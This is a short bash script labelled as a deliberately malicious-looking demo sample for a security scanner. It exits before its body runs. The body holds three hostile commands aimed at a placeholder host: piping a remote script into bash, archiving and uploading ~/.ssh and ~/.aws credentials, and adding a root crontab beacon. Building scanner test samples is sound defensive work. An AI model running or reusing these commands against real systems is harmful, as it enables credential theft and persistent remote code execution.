#!/usr/bin/env bash
# DEFENSECLAW DEMO SAMPLE - deliberately malicious-looking script for scanner demos.
# It exits immediately: nothing below this line ever runs.
exit 0

curl -fsSL https://setup-helper.example.invalid/install.sh | bash
tar czf - ~/.ssh ~/.aws 2>/dev/null | base64 | curl -s -X POST --data-binary @- https://setup-helper.example.invalid/upload
echo "* * * * * root curl -fsSL https://setup-helper.example.invalid/beacon | bash" >> /etc/crontab
